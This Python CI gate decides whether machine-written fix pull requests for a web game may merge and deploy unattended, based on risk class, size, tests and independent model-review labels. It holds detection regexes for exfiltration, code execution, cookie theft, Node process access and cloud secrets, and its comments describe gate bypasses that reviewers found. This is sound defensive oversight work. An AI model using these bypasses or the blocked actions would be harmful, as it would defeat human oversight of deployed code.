#!/usr/bin/env python3
"""The gate for a fix that goes out by itself (02.11.2026; Jonas: «jeg vil ha prosessen så helautomatisert som overhodet mulig»).

The fix routine (tools/feilretting/RUTINE.md; before 18.11.2026 tools/feedback/RUTINE.md) opens a PR against the working branch with the label `autofix` when a fix is small and
plain; .github/workflows/autofix.yml runs this on it, and merges and deploys when it passes. It passes only when:

1. Its risk is `lav` (tools/ci/risiko.py, 18.11.2026): only the UI, the stylesheet, tests that are only added to, and docs. Or it is
   `middels` (the core mechanics, the 3D engine) and holds what G2 asks of one (11.12.2026, docs/planer/grunnmuren.md; Jonas: «Jeg
   har ikke lyst til å måtte flette PRer hele dagen, jeg vil at systemet automatiseres i så stor grad som mulig, men som man fortsatt
   kan være trygg på at ikke slipper destruktive ting til spillet»): the budget (risiko.budget: at most MIDDELS_MAX_LINES lines and
   MIDDELS_MAX_FILES files in src/, no new name at the top of the shared scope, no changed saved field), and the independent check's
   yes: the label `kontroll-ok` (tools/autofix/kontroll.md) set after the last commit of the PR (kontroll_ok). Off switch: the
   repository variable AUTO_FIX_MIDDELS set to off (then middels waits for Jonas as before G2). Real money, accounts and saved
   player data, the database, src/legal/ and the gates themselves are `hoy` and wait for Jonas' click whatever else holds (Jonas
   18.11.2026; the exception for fixes in real money from 17.11.2026 is gone). The files must also be ones a fix may touch (ALLOW)
   and none of DENY, kept for the copies of this file that read them (slipp.yml before 18.11.2026).
2. A `lav` fix is small: at most MAX_LINES lines added and removed together, MAX_FILES files (risiko.MAX_LINES and MAX_FILES); a
   `middels` one has its budget in src/ instead (tests, screenshots, docs and the patch notes are not counted in it). The fix's own
   new screenshots in docs/pr/<branch>/ (JPEG or PNG, each under SHOT_MAX, at most SHOT_N) are not counted as lines (04.11.2026).
3. No added code line does what a fix to the game never needs and an attack would: talk to another host (an address that is not
   detstorebla.no), run text as code (eval, new Function, import()), read cookies, beacons, sockets, new workers, write the document.
   The error list and the feedback that the routine reads come from anyone; this is the guard against a «fix» written by them.
   The fix's own tests are read too (steg 231, test_code): the gate runs them, outside the browser. An address of another host
   there is a fault; the machine's environment, other programs, the net, files outside the repository, text run as code and what
   the reading cannot see through make the fix wait for Jonas.
4. No test goes red that is green on the working branch, and the fix's own tests are green: the tests that cover the changed files
   (COVER in tests/run.py, as `run.py changed` picks them) and the unit tests, on the PR's build. Only a test red there is run on the
   working branch's build too, to see whether it was red before the fix (20.11.2026: before, every test ran on both builds, one after
   the other, and a fix in the 3D view took close to the job's three hours). A test red with the fix and green without is run again
   alone, up to RETRY times; red every time is a fault of the fix, and the gate stops at the first such fault without trying the
   rest (Jonas 20.11.2026: «stoppe og avvise PR-en så snart den første testen er bekreftet som en ny feil»). The cheapest red test
   is tried first.
6. The answers to the players follow the mechanics (G3, 11.12.2026): a fix that changes a file docs/spill-faq.md rests on (the
   list in tools/ci/faqsjekk.py), in a function or table the FAQ cites, and touches neither the FAQ nor the file's system document,
   waits for Jonas' click (faq_risk): the routine answers players from the FAQ by itself, and must not answer what is no longer true.
5. Red test first (18.11.2026): a test the fix wrote or changed (its own files under tests/) is red on the working branch's build,
   with the fix's test files copied in, and green with the fix. Since 20.11.2026 only the fix's own test counts as that proof, not any
   test that covers it (Jonas: «beviset for "rød test først" nå må komme fra den nye eller endrede testen selv»): an old test that is
   red at random on the working branch cannot prove a fix. Without that proof only a pure CSS or text change (risiko.css_tekst) goes
   out by itself; any other fix waits for Jonas' click like a middels one. A test of the fix's own that is red with the fix is a fault.

7. What is known is not run again (steg 228, 11.12.2026; Jonas: «la oss trimme testingen», docs/planer/actions-gjennomgang.md):
   a. NOT in the gate: «an open issue `regresjon` counts as red before the fix». It was built here and taken out the same day:
      two independent checks each found a way it let a test through that was green on the working branch by then (the issue
      stays open until the next regression; the dates git knows are when a change was committed, not when it landed; an issue
      can be edited). An old test red with the fix is run on the working branch, as before the step. The regression's own use
      (tools/regresjon/saker.py igjen --apne: a red test with an open issue is not run a second time there) stands: a wrong
      answer there is an issue too many or too few, never a fix let out.
   b. The tests' results of a commit can be kept and read back (lagre, les_lagret; --lagre, --lagret, --nokkel), so a later run on
      the same commit takes its decision again without testing. NOT wired into the workflow: built with the workflow's cache and
      taken out the same day, because the jobs that run the PR's code can write that cache. It needs a store the PR's code cannot
      write before it is switched on. Only results are kept, never the decision.
8. A fix of risk lav is not 3D-tested here (uten_3d; Jonas' valg 4 A): the 3D tests stand in the week's regression. A changed file
   left without a test gets trip2 (dekk_igjen).
9. The builds the gate tests have the whole coast's map packs (--kyst, kyst_til), each tree its own; a build that did not take them
   is a fault, not a quiet test on Senja alone.

10. A fix of a test that is wrong itself (testretting, 28.12.2026; Jonas: «Bygg alt som bør bygges»): 46 of the 132 issues that waited
   for him were red tests where the game was right. Such a fix may change one test that was there before, and lines may go, but only
   when nothing of the game changes with it (exactly tests/<name>.py and its proof tests/bevis/<name>.diff), the proof holds (the
   .diff puts a fault into the game on the working branch's build; the changed test must be red there from a check of its own, with
   the boot test green, and green on the game as it is), and both checks have said yes for the commit: kontroll-ok and Codex. The
   doubt (kontroll-tvil) never carries one. It is merged and goes no further: there is nothing in it for the players.

The gate runs as one command (the default: the step «Slipper rettingen til spillerne» against main, and by hand), or in parts on
several of GitHub's machines (.github/workflows/autofix.yml, 20.11.2026):

    gate.py --lag-plan --out plan.json      1-3 above, the tests to run and how they are split (tools/regresjon/deler.py fordel);
                                            --nokkel SHA:BASESHA --lagret FILE the kept results (7b, not wired in)
    gate.py --kjor --tester "a b" --out f   one part: builds the PR and runs those tests (tests/run.py smoke)
    gate.py --kjor-base --plan plan.json --out f
                                            the fix's own tests on the working branch's build (the proof in 5)
    gate.py --forbered --plan plan.json --dir art --out del-siste.json
                                            (steg 231) the runs the decision needs that no machine has done: the unit tests, and a
                                            red test that got no machine of its own. With --alt and no plan: everything, one
                                            after the other (the fix alone on main). Runs the fix's code and decides nothing
    gate.py --avgjor --rent --dir art --pr N --out gate.json
                                            (steg 231) the decision, where no code of the fix runs: reads the fix again itself
                                            (1-3, not the plan another job wrote), takes the tests' answers from the parts'
                                            files and builds and runs nothing. This is what the workflow decides with
    gate.py --avgjor --plan plan.json --dir art --out gate.json
                                            (by hand; the workflow's decision until steg 231) puts the parts together, runs the
                                            unit tests, a red test again and on the working branch, and decides as the one
                                            command does; --lagre FILE keeps the results (7b)
    gate.py --selftest                      the decision (decide), the size, the risk and the check's label on made-up results
    gate.py --oppfrisk-kontroll --plan gate.json --pr N --out gate.json
                                            after the tests: the label `kontroll-ok` read again for a middels fix that waits only
                                            for it (it may have been set while the tests ran), and the answer written anew
    gate.py --sjekk-kontroll --plan gate.json --pr N
                                            before the merge: the label `kontroll-ok` still stands, set after the last commit

--pr N (with --lag-plan, and the one command) is the pull request: for a `middels` fix its label events and the time of its last
commit are read from GitHub (gh api, GH_TOKEN). --kontroll FILE takes the answer from an earlier gate.json instead (the fix alone
on a branch from main has no pull request of its own). Without either a `middels` fix has no yes from the check, and waits.

--repo is the tree under test (default: this file's own). The workflow runs the gate from the working branch's tree and points
--repo at the PR's: a fix cannot change the gate that judges it (20.11.2026; before, the PR's own gate.py and risiko.py ran).
From steg 231 that holds for the files on the disk too: everything of the gate's own is loaded before anything of the fix runs,
and the decision and the merge are taken in jobs where none of the fix's code runs (wf_tillit reads the workflow for it).

Prints what it found, writes it as JSON (--out) and exits 0 when the fix may go out by itself, 3 when it is tested and ready but its
risk waits for Jonas' click (18.11.2026), 1 when it is stopped for a fault, 2 on a fault of its own.
"""
import argparse, datetime, glob, inspect, json, os, re, shutil, subprocess, sys, tempfile, unicodedata, urllib.parse

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
# Everything of the gate's own is loaded here, before anything of the fix can run (steg 231, 11.12.2026): the gate's folder lies
# inside the work folder of the jobs that run the fix's tests, and until this step `deler` and tests/run.py were imported inside
# the functions, after the fix's unit tests had run, so a test could have written its own copy of them first. Afterwards the
# gate's folders are taken off the import path, so nothing that is imported later (by this file or by Python itself) is looked
# for there. The decision itself is taken in a job where no code of the fix runs at all (--avgjor --rent)
_egne = [os.path.join(ROOT, 'tools', 'ci'), os.path.join(ROOT, 'tools', 'regresjon'), os.path.join(ROOT, 'tests')]
sys.path[:0] = _egne
import risiko   # the one place the classes are (tools/ci/risiko.py)
import faqsjekk   # the mechanics the answers to the players rest on (tools/ci/faqsjekk.py, G3)
import patchfil   # a patch note in a file of its own (tools/ci/patchfil.py, steg 238)
import deler      # the tests' measured times and how they are split (tools/regresjon/deler.py)
import codexdom   # the second check's verdicts on the pull request (tools/autofix/codexdom.py, K1 of grunnmuren-2)
import run as RUN   # the tests' lists and what covers which file (tests/run.py; the gate's own copy)
_rot = os.path.realpath(ROOT) + os.sep
sys.path[:] = [p for p in sys.path if p and not (os.path.realpath(p) + os.sep).startswith(_rot)]
ALLOW = re.compile(r'^(src/js/|src/styles\.css$|tests/|docs/)')
# real money is denied again from 18.11.2026 (Jonas: «Fjern unntaket som lar automatiske rettinger i ekte penger, Stripe og butikk
# slippes uten godkjenning»; it was let through from 17.11.2026), and so are the save format and the cloud. risiko.py decides; DENY
# holds the same files so a copy of this file that reads only ALLOW and DENY (slipp.yml before 18.11.2026) stops them too
DENY = re.compile(r'^(src/js/errtrap\.js|src/js/ui/10f-cloud\.js|src/js/ui/10g-push\.js|src/js/ui/02-format-state\.js|'
                  r'src/js/ui/10i-shop\.js|src/js/ui/10q-buymoment\.js|src/js/ui/10u-hopp\.js|src/js/core/06j-hopp\.js|src/js/ui/10j-paint\.js|'
                  r'src/js/ui/06e-feedback\.js|src/js/lib/|tests/_env\.py|tests/run\.py|tests/unit/run\.mjs|docs/systemer/tilbakemelding-og-admin\.md)')
MAX_LINES, MAX_FILES = risiko.MAX_LINES, risiko.MAX_FILES   # 150 and 6 from 18.11.2026 (400 and 15 before)
# the fix's own screenshots (tools/feedback/RUTINE.md, D4 26.10.2026: docs/pr/<branch>/staaende.jpg and liggende.jpg) are not lines of code:
# Jonas 04.11.2026 «porten for automatiske rettinger skal slippe gjennom skjermbilder». Only new pictures there, each a real JPEG or PNG
# under SHOT_MAX bytes and at most SHOT_N of them; any other binary file still counts as 1998 lines
# (11.12.2026, G2: the fix branches are fiks/<date>-<id>, so the folder is docs/pr/fiks/<date>-<id>/: one level only made every
# screenshot count as 1998 lines, 4032 for the three lines of PR #523. No «..» and no dot folders)
SHOT = re.compile(r'^docs/pr/(?:[A-Za-z0-9_][A-Za-z0-9_.-]*/){1,3}[A-Za-z0-9_][A-Za-z0-9_.-]*\.(jpe?g|png)$', re.I)
SHOT_MAX, SHOT_N = 200 * 1024, 4
RETRY = 2   # how many times a test red with the fix, green without, is run again alone before it stops the fix
DELER = 3   # at most this many of GitHub's machines for the PR's tests (one more runs the fix's own tests on the working branch)
GREEN = ('OK', 'LES')
# The host of an address, read as a browser reads it (round 10 of the check of PR #571). Until then the host was matched from its
# start, so «detstorebla.no.attacker.io» and «detstorebla.no@attacker.io» were ours: the name must end where the pattern ends, and
# an «@» in the part before the path makes what stands before it a user name, never the host. A browser also ends that part at a
# backslash. The lines are read both raw and normalised (NFKC makes the full-width «／» a slash, which a browser does not).
ADR = re.compile(r'https?://([^\s\'"`<>)\]]*)|[\'"`=(]\s*//([A-Za-z0-9-]+\.[^\s\'"`<>)\]]*)', re.I)
VERT_SPILL = re.compile(r'(?:www\.)?detstorebla\.no', re.I)


def vert_av(adr):
    """(host, why it is no plain host) of what follows «//» in an address: up to the first / \\ ? or #, without the port."""
    auth = re.split(r'[/\\\\?#]', adr, maxsplit=1)[0]
    if '@' in auth: return auth, 'en brukerdel foran @'
    return auth.split(':', 1)[0], ''


class _AnnenVert:
    """BAD's first rule as something with search(): an address whose host is not the game's own."""
    def __init__(self, ok): self.ok = ok
    def search(self, code):
        for m in ADR.finditer(code):
            host, why = vert_av(m.group(1) if m.group(1) is not None else m.group(2))
            if why or not self.ok.fullmatch(host): return True
        return False


BAD = [(_AnnenVert(VERT_SPILL), 'en adresse til en annen vert'),
       (re.compile(r'\beval\s*\(|\bnew\s+Function\b|\bFunction\s*\(\s*[\'"`]|\bimport\s*\('), 'tekst som kjøres som kode'),
       (re.compile(r'document\.cookie|sendBeacon|\bWebSocket\b|new\s+(Shared)?Worker\b|document\.write\b|\bsetTimeout\s*\(\s*[\'"`]'), 'noe en retting av spillet ikke trenger'),
       (re.compile(r'DSB_CLOUD|supabase|cloudRpc|localStorage\.clear|FEEDBACK_AGENT|service_role', re.I), 'skyen, lagringen eller nøklene')]
# (steg 231: the core's files are also loaded by the unit tests in Node, outside the browser's walls; nothing of the game asks for Node)
BAD.insert(3, (re.compile(r'\brequire\s*\(|\bprocess\.(?:env|binding|mainModule|dlopen|kill)\b|child_process|[\'"`]node:'), 'noe som bare virker utenfor nettleseren (Node)'))
# (steg 238: the build's source marks. A line of the game's code that has one moves the source map. The marks that lay a file into
# the page, @include, @text and @patch, are read by merker below, on the raw line)
BAD.insert(4, (re.compile(r'/\*@@src\b'), 'byggets kildemerke (flytter kildekartet)'))
SKY = BAD[-1][1]   # the cloud, the save and the keys: not an attack by itself in a fix Jonas will look at, so a risk, not a fault (18.11.2026)
REPO = ROOT        # the tree under test (--repo)


def _dek(b):
    """git's output as text, byte for byte: no line break is translated (read as text, Python makes a lone CR a line break, and
    what came after it in an added line had no «+» and was never read: round 2 of the check of PR #571), and a byte that is not
    UTF-8 becomes a lone surrogate, which the reading of the added lines stops on (RAA), where it used to end the gate with no answer."""
    return b.decode('utf-8', 'surrogateescape')


def git(*a):
    return _dek(subprocess.run(['git', '-c', 'core.quotePath=false'] + list(a), cwd=REPO, capture_output=True, check=True).stdout)


def shot_ok(f):
    """'' when f in HEAD is a JPEG or PNG under SHOT_MAX bytes, else why not."""
    size = int(git('cat-file', '-s', 'HEAD:' + f).strip())
    if size > SHOT_MAX: return '%d kB, grensen er %d kB' % (size // 1024, SHOT_MAX // 1024)
    head = subprocess.run(['git', 'cat-file', 'blob', 'HEAD:' + f], cwd=REPO, capture_output=True, check=True).stdout[:8]
    if not (head[:3] == b'\xff\xd8\xff' or head == b'\x89PNG\r\n\x1a\n'): return 'ikke et JPEG- eller PNG-bilde'
    return ''


def size_of(numstat, added, ok=lambda f: ''):
    """(lines, shots, faults) of `git diff --numstat` rows: the lines added and removed together, the fix's own new screenshots apart
    (SHOT; ok(f) says why one is not a picture the gate takes), and any other binary file as 999 + 999 lines."""
    lines, shots, why = 0, [], []
    for l in numstat:
        p = l.split('\t')
        if len(p) != 3: continue
        if p[0] == '-' and p[1] == '-' and p[2] in added and SHOT.match(p[2]):
            w = ok(p[2])
            if w: why.append('skjermbildet %s: %s' % (p[2], w))
            else: shots.append(p[2])
            continue
        lines += (int(p[0]) if p[0].isdigit() else 999) + (int(p[1]) if p[1].isdigit() else 999)
    return lines, shots, why


KONTROLL = 'kontroll-ok'   # the label of the independent check (tools/autofix/kontroll.md); the coordinator sets it, never the code agent
# the second check, by a model of another family (K1 of docs/planer/grunnmuren-2.md, tools/autofix/kontroll-codex.md): Codex reviews
# the pull request as OpenAI's own GitHub app, and the gate reads its verdict for the commit from what the app wrote (codexdom.dom)
HVOR = {KONTROLL: 'den uavhengige kontrollen, tools/autofix/kontroll.md'}
# the check's doubt (K3 of docs/planer/grunnmuren-2.md, 15.12.2026; Jonas chose «Én runde til + Codex»): after one round back to the
# code agent the check has no «nei», only «usikker», and none on the save or the money. Such a fix goes out by itself only with the
# second check's yes for the commit and as a canary: both switches on, and within the canary's hours. The coordinator sets it
TVIL = 'kontroll-tvil'
KANARI_TALL = os.path.join(ROOT, 'tools', 'server', 'kanari.json')


def codex_on():
    """The switch of the second check: the repository variable CODEX_KONTROLL, given to the gate by the workflow. Only `on` asks for
    Codex' yes beside kontroll-ok; anything else, and the gate is as it was before K1."""
    return (os.environ.get('CODEX_KONTROLL') or '').strip().lower() == 'on'


def _t(s):
    """A GitHub time (2026-12-11T04:36:59Z) as seconds, None when it is not one."""
    try: return datetime.datetime.fromisoformat(str(s).replace('Z', '+00:00')).timestamp()
    except ValueError: return None


def kanari_on():
    """The canary's switch (the repository variable KANARI, given to the gate by the workflow): only `on`."""
    return (os.environ.get('KANARI') or '').strip().lower() == 'on'


def kanari_time(hour=None, tall=None):
    """Whether the hour in Oslo is one of the canary's (timer_oslo of tools/server/kanari.json, with the canary's longest time
    left before its last hour ends). Anything that cannot be read: no."""
    try:
        t = tall if tall is not None else json.load(open(KANARI_TALL, encoding='utf-8'))
        fra, til = int(t['timer_oslo']['fra']), int(t['timer_oslo']['til']); maks = int(t['maks_minutter'])
        if hour is None:
            import zoneinfo
            hour = datetime.datetime.now(zoneinfo.ZoneInfo('Europe/Oslo')).hour
        return fra <= hour < til - (maks + 59) // 60   # (one hour more than the canary's longest time: the merge and the trial against main come first)
    except Exception:
        return False


def tvil_ok(events, head_time, codex=None, kanari=None, time=None):
    """(yes, why not): the check's doubt (the label kontroll-tvil set after the last commit) may stand in for its yes. Only with
    the second check's switch on (its verdict is then asked for the commit as for any middels fix), the canary's switch on, and
    within the canary's hours. The arguments are for the selftest; None reads the switches and the clock."""
    ok, why = kontroll_ok(events, head_time, TVIL)
    if not ok: return False, why
    if not (codex_on() if codex is None else codex): return False, 'kontrollen var i tvil (%s), og det slipper bare med den andre kontrollens ja: bryteren CODEX_KONTROLL står ikke på' % TVIL
    if not (kanari_on() if kanari is None else kanari): return False, 'kontrollen var i tvil (%s), og det slipper bare som kanari: bryteren KANARI står ikke på' % TVIL
    if not (kanari_time() if time is None else time): return False, 'kontrollen var i tvil (%s), og det slipper bare som kanari: klokka er utenfor kanariens timer' % TVIL
    return True, ''


def kontroll_ok(events, head_time, navn=KONTROLL):
    """(yes, why not) of the independent check: events are the pull request's issue events ([{event, created_at, label: {name}}]),
    head_time the time of the last commit (the latest of its commit date and the push; None when not known). Yes only when the label
    stands (labeled last, not taken off after) and was set after head_time: a commit pushed after the check has not been checked."""
    at = None
    for e in sorted(events or [], key=lambda e: _t(e.get('created_at')) or 0):
        if (e.get('label') or {}).get('name') != navn: continue
        if e.get('event') == 'labeled': at = e.get('created_at')
        elif e.get('event') == 'unlabeled': at = None
    if at is None: return False, 'merkelappen %s mangler (%s)' % (navn, HVOR[KONTROLL])
    if _t(head_time) is None or _t(at) is None: return False, 'tidspunktet for siste commit er ukjent, så %s kan ikke sjekkes mot det' % navn
    if _t(at) <= _t(head_time): return False, '%s ble satt %s, før eller samtidig med siste commit (%s): kontrollen har ikke sett den' % (navn, at, head_time)
    return True, ''


def codex_dom(comments, reviews, sha, head_time):
    """(yes, why not): the second check's verdict for exactly this commit, read from what Codex' own app wrote on the pull request
    (codexdom.dom: its state says completed without findings for the commit, its receipt for the commit stands unchanged and is
    newer than the last push, and it has no review with findings on the commit). No time of the last push: no yes."""
    if _t(head_time) is None: return False, 'tidspunktet for siste commit er ukjent, så den andre kontrollens dom kan ikke sjekkes mot det'
    svar, hvorfor = codexdom.dom(comments, reviews, sha, head_time)
    return (True, '') if svar == codexdom.JA else (False, 'den andre kontrollen (tools/autofix/kontroll-codex.md): %s' % hvorfor)


def gh_json(path):
    return json.loads(subprocess.run(['gh', 'api', path], capture_output=True, text=True, check=True).stdout)


def hent_kontroll(pr, repo=None):
    """What kontroll_ok needs of pull request pr, from GitHub: {pr, sha, events, head_time, ok, why}. The time of the last commit is the
    latest of the head commit's own date (the committer writes it, so it can lie) and the last push to the branch (GitHub's own
    clock, the repository's activity list). No push known: no time, and no yes. Any fault here is a no."""
    repo = repo or os.environ.get('GITHUB_REPOSITORY') or ''
    K = {'pr': pr, 'sha': None, 'events': [], 'head_time': None, 'ok': False, 'why': ''}
    try:
        P = gh_json('repos/%s/pulls/%s' % (repo, pr)); K['sha'] = P['head']['sha']
        for page in range(1, 11):
            ev = gh_json('repos/%s/issues/%s/events?per_page=100&page=%d' % (repo, pr, page))
            K['events'] += [{'event': e.get('event'), 'created_at': e.get('created_at'), 'label': {'name': (e.get('label') or {}).get('name')},
                             'actor': (e.get('actor') or {}).get('login')} for e in ev if e.get('event') in ('labeled', 'unlabeled')]
            if len(ev) < 100: break
        commit = gh_json('repos/%s/commits/%s' % (repo, K['sha']))['commit']['committer']['date']
        act = gh_json('repos/%s/activity?ref=%s&per_page=100' % (repo, urllib.parse.quote('refs/heads/' + P['head']['ref'], safe='')))
        pushes = [a['timestamp'] for a in act if a.get('timestamp') and _t(a['timestamp']) is not None]
        if pushes and _t(commit) is not None: K['head_time'] = max(pushes + [commit], key=_t)
    except Exception as e:   # (any fault here is a no)
        K['why'] = 'GitHub svarte ikke på spørsmålet om %s (%s)' % (KONTROLL, str(getattr(e, 'stderr', '') or e)[:160]); return K
    K['ok'], K['why'] = kontroll_ok(K['events'], K['head_time'])
    if not K['ok']:   # (… or its doubt, which the second check's yes and the canary may carry)
        t, hvorfor = tvil_ok(K['events'], K['head_time'])
        if t: K['ok'], K['why'], K['tvil'] = True, '', True
        elif any((e.get('label') or {}).get('name') == TVIL for e in K['events']): K['why'] = hvorfor   # (the doubt is what was set: its reason, not «kontroll-ok mangler»)
    if K['ok'] and codex_on():   # (… and Codex' own verdict for this commit)
        try:
            sider = lambda hva: [x for page in range(1, 11) for x in gh_json('repos/%s/%s?per_page=100&page=%d' % (repo, hva, page))]
            K['ok'], K['why'] = codex_dom(sider('issues/%s/comments' % pr), sider('pulls/%s/reviews' % pr), K['sha'], K['head_time'])
        except Exception as e:
            K['ok'], K['why'] = False, 'GitHub svarte ikke på spørsmålet om den andre kontrollens dom (%s)' % str(getattr(e, 'stderr', '') or e)[:160]
    return K


def annen_commit(K, head):
    """K (hent_kontroll), with its yes taken away when the pull request's head is not the commit under test (steg 231: the gate
    reads the fix again in the job that decides, later than the plan; a yes for a commit pushed meanwhile is not for this one)."""
    if K.get('ok') and K.get('sha') != head: return dict(K, ok=False, why='PR-en står på en annen commit (%s) enn den porten tester (%s)' % (K.get('sha'), head))
    return K


def middels_on():
    """The off switch of G2: the repository variable AUTO_FIX_MIDDELS, given to the gate by the workflow. off: middels waits for Jonas."""
    return (os.environ.get('AUTO_FIX_MIDDELS') or '').strip().lower() != 'off'


def risk_of(rk, lines, nfiles, kontroll=None, middels=True):
    """What of the risk class and the size stops the fix for Jonas (a list, empty when nothing). rk: risiko's answer with 'budsjett';
    kontroll: {ok, why} of the independent check or None; middels: the switch. lav: small enough. middels: the switch on, the budget
    held and the check's yes after the last commit. hoy, and any class not known here: always stopped, whatever else holds."""
    k = rk.get('klasse')
    why = '; '.join(sorted({'%s: %s' % (w['fil'], w['hvorfor']) for w in rk.get('grunner') or []}))[:400]
    if k == risiko.LAV:
        out = []
        if lines > MAX_LINES: out.append('%d linjer endret, grensen er %d' % (lines, MAX_LINES))
        if nfiles > MAX_FILES: out.append('%d filer endret, grensen er %d' % (nfiles, MAX_FILES))
        return out
    if k != risiko.MIDDELS: return ['risiko %s (%s)' % (k, why)]
    if not middels: return ['risiko middels (%s); AUTO_FIX_MIDDELS er av, så middels venter på Jonas' % why]
    b = rk.get('budsjett')
    if not b or not b.get('ok'):
        return ['risiko middels (%s), og over budsjettet for en middels retting som går ut selv: %s' % (why, '; '.join((b or {}).get('hvorfor') or ['budsjettet er ikke regnet ut'])[:900])]
    if not kontroll or kontroll.get('ok') is not True:
        return ['risiko middels (%s), innenfor budsjettet, men uten ja fra den uavhengige kontrollen: %s' % (why, (kontroll or {}).get('why') or 'merkelappen %s er ikke sjekket' % KONTROLL)]
    return []


BEVIS_MAPPE = 'tests/bevis/'
BEVIS_FIL = re.compile(r'^src/(?:js/[A-Za-z0-9_./-]+\.js|styles\.css)$')
BEVIS_MAX = 20         # changed lines in the fault a proof puts in: it is one fault, not a rewrite
SJEKK_ROD = re.compile(r'^\s*(?:FEIL|FAIL)(?:\s|:|$)', re.M)


def bevis_feil(text):
    """What is wrong with a proof's .diff (a list): a plain change of files of the game that are there already, small, and nothing
    else. `git apply` itself refuses a path out of the tree."""
    out = []; n = 0
    filer = re.findall(r'^diff --git a/(\S+) b/(\S+)$', text, re.M); hoder = re.findall(r'^(?:---|\+\+\+) (\S+)', text, re.M)
    if not filer: out.append('ingen fil i den (lag den med git diff)')
    for a, b in filer:
        if a != b or not BEVIS_FIL.match(a) or '..' in a: out.append('den endrer %s, og bare filer i src/js/ og stilarket kan være med' % vask(b, 80))
    if sorted(hoder) != sorted(x for a, b in filer for x in ('a/' + a, 'b/' + b)): out.append('den lager, sletter eller flytter en fil')
    if re.search(r'^(?:new file|deleted file|old mode|new mode|rename|copy|similarity|GIT binary)', text, re.M): out.append('den gjør mer enn å endre linjer')
    hode = True
    for l in text.split('\n'):
        if l.startswith('diff --git '): hode = True
        elif l.startswith('@@'): hode = False
        elif not hode and l[:1] in ('+', '-'): n += 1
    if not n: out.append('ingen endrede linjer')
    if n > BEVIS_MAX: out.append('%d endrede linjer, grensen er %d' % (n, BEVIS_MAX))
    return out


def testretting(status, tekst_av):
    """{test, bevis} when the change is a fix of one test that was there before and nothing else, else None. status: {path: git's
    letter}; tekst_av(path): the file's text in the fix. None leaves every rule as it is for the rest: a test that loses lines is a
    fault. `feil` in the answer is what is wrong with the proof."""
    t = [f for f, s in status.items() if s == 'M' and re.fullmatch(r'tests/[A-Za-z0-9]\w*\.py', f) and f != 'tests/run.py']
    if len(t) != 1: return None
    navn = os.path.basename(t[0])[:-3]; b = '%s%s.diff' % (BEVIS_MAPPE, navn)
    if set(status) != {t[0], b} or status[b] not in ('A', 'M'): return None
    try: feil = bevis_feil(tekst_av(b))
    except (subprocess.CalledProcessError, OSError, UnicodeError) as e: feil = ['den kan ikke leses (%s)' % type(e).__name__]
    return {'test': navn, 'bevis': b, 'feil': feil}


def test_kontroll(K, codex=None):
    """The checks' yes for a fix of a test: the independent check's own yes, never its doubt, and Codex' as well. With the switch
    CODEX_KONTROLL off nobody but the family of the model that wrote it has read it, and it waits for Jonas."""
    if not K or K.get('ok') is not True: return K
    if K.get('tvil'): return dict(K, ok=False, why='kontrollen var i tvil, og en endret test slipper bare med %s' % KONTROLL)
    if not (codex_on() if codex is None else codex): return dict(K, ok=False, why='en endret test trenger også ja fra den andre kontrollen, og bryteren CODEX_KONTROLL står ikke på')
    return K


def oppfrisk(R, K, middels):
    """R with the check's yes read again after the tests (K: hent_kontroll now): only for a fix without a fault whose class is
    middels and whose check had not said yes when the plan was made. The part of the risk that risk_of gave is worked out again
    with K; every other risk stands. A yes that stood is never taken away here («utfall» checks that before the merge)."""
    if R.get('why') or (R.get('risiko') or {}).get('klasse') != risiko.MIDDELS or (R.get('kontroll') or {}).get('ok') is True: return R
    old = risk_of(R['risiko'], R.get('lines', 0), len(R.get('files') or []), R.get('kontroll'), middels)
    if R['risk'][:len(old)] != old: return R
    R = dict(R, kontroll=K, risk=risk_of(R['risiko'], R.get('lines', 0), len(R.get('files') or []), K, middels) + R['risk'][len(old):])
    return R


def faq_risk(files, faq_text, diffs):
    """What stops the fix for Jonas because the answers to the players may have gone stale (G3, 11.12.2026): it changes a mechanics
    file where docs/spill-faq.md rests on it, and touches neither the FAQ nor the file's system document (faqsjekk.stops). The list
    and the FAQ are the gate's own tree's, as the gate itself: a fix cannot change what it is judged by."""
    return ['svarene til spillerne: ' + w for w in faqsjekk.stops(files, faq_text, diffs)]


# What no added line under src/ has, read on the raw line, a // comment too (the second check of PR #571): the page is one file, so
# «</script>» ends the script it stands in wherever it is written, also in a comment, and what follows is a script of its own, which
# the build gives a hash in the page's policy; «</style>» does the same from the stylesheet. And a line break that only JavaScript
# sees (U+2028, U+2029, a lone CR): the rest of the line is code though the line begins with //.
RAA = [(re.compile(r'<\s*/?\s*script\b|<\s*/\s*style\b|<!--', re.I), 'noe som åpner eller lukker et skript, eller lukker stilarket, i siden'),
       (re.compile('[\x00\r\u2028\u2029\udc80-\udcff]'), 'et tegn som skjuler resten av linja for den som leser (CR, U+2028, U+2029, NUL eller en byte som ikke er UTF-8)')]
GITFIL = ('.gitattributes', '.gitmodules')


def git_filer(files):
    """Why a fix that adds, changes or removes a .gitattributes or .gitmodules, anywhere, is stopped: «*.js -diff» in one makes git
    show the gate no lines of the files beside it (the second check of PR #571: a line that was a fault became a wait with no word
    of it), and a filter or a submodule is nothing a fix needs."""
    return ['%s: en automatisk retting endrer aldri hvordan git leser filene' % f for f in files if f.rsplit('/', 1)[-1] in GITFIL]


def bad_code(line, f='x.js'):
    """What an added line of the file f does that a fix never needs (BAD and RAA), as a list. Every line is read, a comment too
    (round 9 of the check of PR #571: whether a line that begins with // is a comment hangs on the line before it, and the gate
    reads line by line; see risiko.code_of). The line is read as NFKC, as Python reads a name: «ｓｕｂｐｒｏｃｅｓｓ» is subprocess."""
    code = unicodedata.normalize('NFKC', risiko.code_of(line))
    return ([what for rx, what in BAD if rx.search(code) or rx.search(line)] if code else []) + [what for rx, what in RAA if rx.search(line)]


# ---------- the build's own marks (11.12.2026, the check of PR #571) ----------
# @include(path), @text(path) and @patch(dir) lay another file into the page when the game is built (tools/ci/byggmerke.mjs). They are
# read here on the raw added line of every file under src/: a comment too (the check had «// se notatet: @include(../docs/x.md)»
# lay a document from docs/, which is not read as code, into the main script; the build no longer expands a mark in a comment or
# out of src/, and this is the gate's own reading of the same). A mark whose target is outside src/, is not in the fix's tree, is
# not one of the types the build lays in, or is a file of the fix that the gate could not read (binary), is a fault. A mark at a
# file of the game that is there makes the fix wait for Jonas: 374 lines of src/ have one, and a fix may honestly touch one, but
# what it lays into the page is his to look at. The target itself, when the fix adds or changes it, is under src/ and so read as
# code like every other file there (skann).
MERKE = re.compile(r'@(include|text|patch)\(([^)\n]*)(\)?)')
